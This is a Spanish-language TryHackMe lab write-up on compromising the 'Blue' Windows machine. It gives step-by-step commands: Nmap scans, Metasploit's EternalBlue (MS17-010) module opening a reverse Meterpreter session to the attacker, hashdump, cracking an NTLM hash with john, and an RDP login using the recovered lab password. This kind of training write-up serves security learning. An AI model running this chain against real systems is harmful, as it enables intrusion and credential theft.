---
layout: writeup
title: Blue - TryHackMe
excerpt: "Para resolver Blue realizamos un reconocimiento inicial para identificar los servicios expuestos, detectando SMB en el puerto 445 de un sistema Windows. Tras confirmar que el host es vulnerable a EternalBlue, utilizamos Metasploit Framework para explotar la vulnerabilidad y obtener acceso al sistema con privilegios NT AUTHORITY\\SYSTEM. Con este acceso realizamos tareas de post-explotación para extraer los hashes de los usuarios y recuperar las credenciales del usuario Jon."
date: 2026-03-14
classes: wide
header:
  teaser: /assets/images/thm-writeup-blue/blue_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - SMB
  - Windows
  - MS17-010
  - EternalBlue
  - RCE
  - Metasploit
---

![Logo Máquina Blue](/assets/images/thm-writeup-blue/blue_logo.png)

Para resolver Blue realizamos un reconocimiento inicial para identificar los servicios expuestos, detectando SMB en el puerto 445 de un sistema Windows. Tras confirmar que el host es vulnerable a EternalBlue, utilizamos Metasploit Framework para explotar la vulnerabilidad y obtener acceso al sistema con privilegios ***NT AUTHORITY\SYSTEM***. Con este acceso realizamos tareas de post-explotación para extraer los hashes de los usuarios y recuperar las credenciales del usuario ***Jon***.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sV --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-blue/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos, el más destacable es el puerto 445.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos, vamos a indagar más sobre el puerto 445, ya que es la vía más probable para comprometer la máquina. Para ello, con Nmap ejecutamos una serie de scripts con las categorías ***"vuln"*** y ***"safe"***, para que nos reporte si hay una vulnerabilidad típica.

```bash
nmap -p 445 --script "vuln and safe" --min-rate 5000 <IP victima>
```

![Escaneo vulnerabilidades Nmap](/assets/images/thm-writeup-blue/scanVulns.png)

Al lanzar los diferentes scripts de Nmap, nos ha reportado que es vulnerable a la vulnerabilidad ***MS17-010*** que permite ***Remote Code Execution (RCE)*** a través del servicio SMBv1. Investigando esta vulnerabilidad, es conocida como ***EternalBlue*** y se aprovecha del servicio SMBv1 de Windows, protocolo utilizado por sistemas Windows para compartir archivos, impresoras y otros recursos dentro de una red.

## Explotación

Para explotar dicha vulnerabilidad, vamos a utilizar Metasploit, ya que con esta herramienta va a ser sencilla de vulnerarla y entablarnos una sesión Meterpreter a nuestra máquina atacante.

Primero abrimos la herramienta Metasploit.

```bash
msfconsole
```

![Metasploit](/assets/images/thm-writeup-blue/metasploit.png)

Seleccionamos el módulo llamado `"exploit/windows/smb/ms17_010_eternalblue"`. 

```bash
search type:exploit ms17-010

use 0
```

![Metasploit Search](/assets/images/thm-writeup-blue/metasploitSearch.png)

Este es el módulo que nos permite entablar una sesión Meterpreter explotando dicha vulnerabilidad (EternalBlue). Para ello, hay que configurar las opciones del módulo para que funcione correctamente.

```bash
set RHOSTS <IP Victima>
set LHOST <IP atacante>
```

![Metasploit Search](/assets/images/thm-writeup-blue/metasploitModuleOptions.png)

Para que funcione correctamente, debereis de indicar vuestras IPs tanto de la máquina víctima como de vuestra máquina atacante. Deberia de tener una configuración parecida a esta.

```bash
options
```

![Metasploit Module](/assets/images/thm-writeup-blue/metasploitModule.png)

Una vez ya configurado, solo debemos de lanzar el exploit de Metasploit y nos debería establecer dicha sesión Meterpreter.

```bash
run
```

![Metasploit Explotation](/assets/images/thm-writeup-blue/metasploitExplotation.png)

Como podemos ver, se ha establecido dicha sesión Meterpreter desde la máquina víctima hacia nuestra máquina atacante. Si hacemos un `getuid`, podemos ver que ya tenemos permisos de Administrador, ya que somos el usuario `NT AUTHORITY\SYSTEM`.

```bash
getuid
```

![Meterpreter Information User](/assets/images/thm-writeup-blue/meterpreterInfoUser.png)

Al ser el usuario `NT AUTHORITY\SYSTEM`, podemos ejecutar o realizar cualquier acción en la máquina víctima.

## Post-explotación

Ahora que tenemos permisos de Administrador, mediante la sesión Meterpreter proporcionada por Metasploit, podemos obtener los hashes de los usuarios de la máquina víctima.

```bash
hashdump
```

![Meterpreter Hashes Users](/assets/images/thm-writeup-blue/meterpreterHashes.png)

Con el anterior comando, nos ha reportado tres usuarios diferentes. Los usuarios `Administrator` y `Guest` presentan hashes vacíos o no crackeables, mientras que el hash del usuario `Jon` sí pudo ser crackeado. Para ello, obtenemos la parte del hash que nos proporciona la contraseña (`ffb43f0de35be4d9917ac0cc8ad57f8d`) y con la herramienta `john` podemos crackear el hash NTLM mediante el diccionario de contraseñas llamado `rockyou.txt`.

```bash
john -w=/usr/share/wordlists/rockyou.txt hashJon --format=NT
```

![Meterpreter Hashes Users](/assets/images/thm-writeup-blue/hashJonCracked.png)

La contraseña para el usuario Jon es: ***alqfna22***

Ahora que tenemos la contraseña de ***Jon***, podemos probar a establecer una conexión mediante el protocolo RDP (Remote Desktop Protocol).

```bash
rdesktop -u Jon -p alqfna22 <IP victima>
```

![Meterpreter Hashes Users](/assets/images/thm-writeup-blue/rdpConnection.png)

Este comando abre una sesión de escritorio remoto con la máquina víctima utilizando el protocolo ***RDP***.

![Meterpreter Hashes Users](/assets/images/thm-writeup-blue/rdpScreenConnection.png)

## Conclusión

En esta máquina se identificó el servicio SMB expuesto durante la fase de reconocimiento. Tras enumerarlo, se confirmó que el sistema era vulnerable a la vulnerabilidad ***MS17-010 (EternalBlue)***. Utilizando ***Metasploit*** se explotó esta vulnerabilidad para obtener acceso con privilegios `NT AUTHORITY\SYSTEM` y, posteriormente, se extrajeron los hashes de los usuarios para recuperar las credenciales del usuario `Jon` y acceder al sistema mediante ***RDP***.